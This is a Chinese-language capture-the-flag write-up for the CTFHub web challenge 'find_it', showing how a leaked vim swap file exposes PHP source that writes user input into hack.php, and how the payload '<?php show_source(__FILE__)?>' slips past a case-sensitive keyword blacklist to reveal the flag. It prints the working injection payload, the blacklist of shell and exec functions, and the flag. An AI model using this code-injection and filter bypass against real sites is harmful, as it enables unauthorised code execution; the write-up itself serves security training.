---
layout: null
---

### 题目名称：find_it

题目来源：CTFHub（原题：2021-第四届红帽杯网络安全大赛-Web-find_it）

题目类别：Web

题目描述：

![find_it 首页](Ch-ph-wp37-1.jpg)

首页只有一张 logo 和两行字，第二行写着 I Can't view my php files?!

### 解题思路

提示说看不到 php 文件，先看 robots.txt，里面直接给了真文件名 1ndexx.php，但直接访问是 404，说明它被 rewrite 掉了。真正的线索是 vim 交换文件，路径是 /.1ndexx.php.swp，前面带个点，这样读到了完整源码。

源码后半段是重点：它先打开 flag.php 读出来，再打开 hack.php 写入，写入的内容是你传的 $_GET['code']，紧接着把 flag.php 的全部内容追加进去。也就是说 hack.php 等于你的代码加 flag.php 的源码。

所以只要让 hack.php 把自己打印出来，flag 就在后半段。code 之前有黑名单和长度限制，黑名单里有 file、flag、cat、read、open 等词，长度不能超过 33。用 show_source(__FILE__) 刚好绕开：show_source 不在黑名单，__FILE__ 是大写，而黑名单里的 file 是小写，preg_match 没加 i 修饰符，匹配不上。

### 详细步骤

1. 看 robots.txt

    ```
    /robots.txt
    ```

    ![robots.txt](Ch-ph-wp37-2.jpg)

    返回 Here is what you want: 1ndexx.php

2. 直接访问 /1ndexx.php 是 404，试各类备份后缀，发现 vim 交换文件能读

    ```
    /.1ndexx.php.swp
    ```

    ![swp 里的源码](Ch-ph-wp37-3.jpg)

3. 源码里的关键部分

    ```php
    $file=fopen("flag.php","r") or die("Unable 2 open!");
    $I_know_you_wanna_but_i_will_not_give_you_hhh = fread($file,filesize("flag.php"));

    $hack=fopen("hack.php","w") or die("Unable 2 open");
    $a=$_GET['code'];
    if(preg_match('/system|eval|exec|base|compress|chr|ord|str|replace|pack|assert|preg|replace|create|function|call|\~|\^|\`|flag|cat|tac|more|tail|echo|require|include|proc|open|read|shell|file|put|get|contents|dir|link|dl|var|dump/',$a)){
        die("you die");
    }
    if(strlen($a)>33){
        die("nonono.");
    }
    fwrite($hack,$a);
    fwrite($hack,$I_know_you_wanna_but_i_will_not_give_you_hhh);
    ```

    hack.php 的内容等于 code 加 flag.php 全文

4. 构造 payload，让 hack.php 打印自己

    ```
    ?code=<?php show_source(__FILE__)?>
    ```

    show_source 不在黑名单，__FILE__ 大写，黑名单里的 file 是小写，匹配不到，长度 29 也在 33 以内

5. 访问生成的 hack.php

    ```
    /hack.php
    ```

    ![hack.php 里的 flag](Ch-ph-wp37-4.jpg)

    页面把 hack.php 全文打印出来，后半段就是 flag.php 的内容

    ```
    <?php show_source(__FILE__)?><?php
    $flag = "ctfhub{bfe62932dd233b3fb6072c58}";
    ?>
    ```

    拿到 ctfhub{bfe62932dd233b3fb6072c58}，获得flag

### Payload

```
?code=<?php show_source(__FILE__)?>
```

（然后访问 /hack.php）

### flag

ctfhub{bfe62932dd233b3fb6072c58}

### 总结&反思
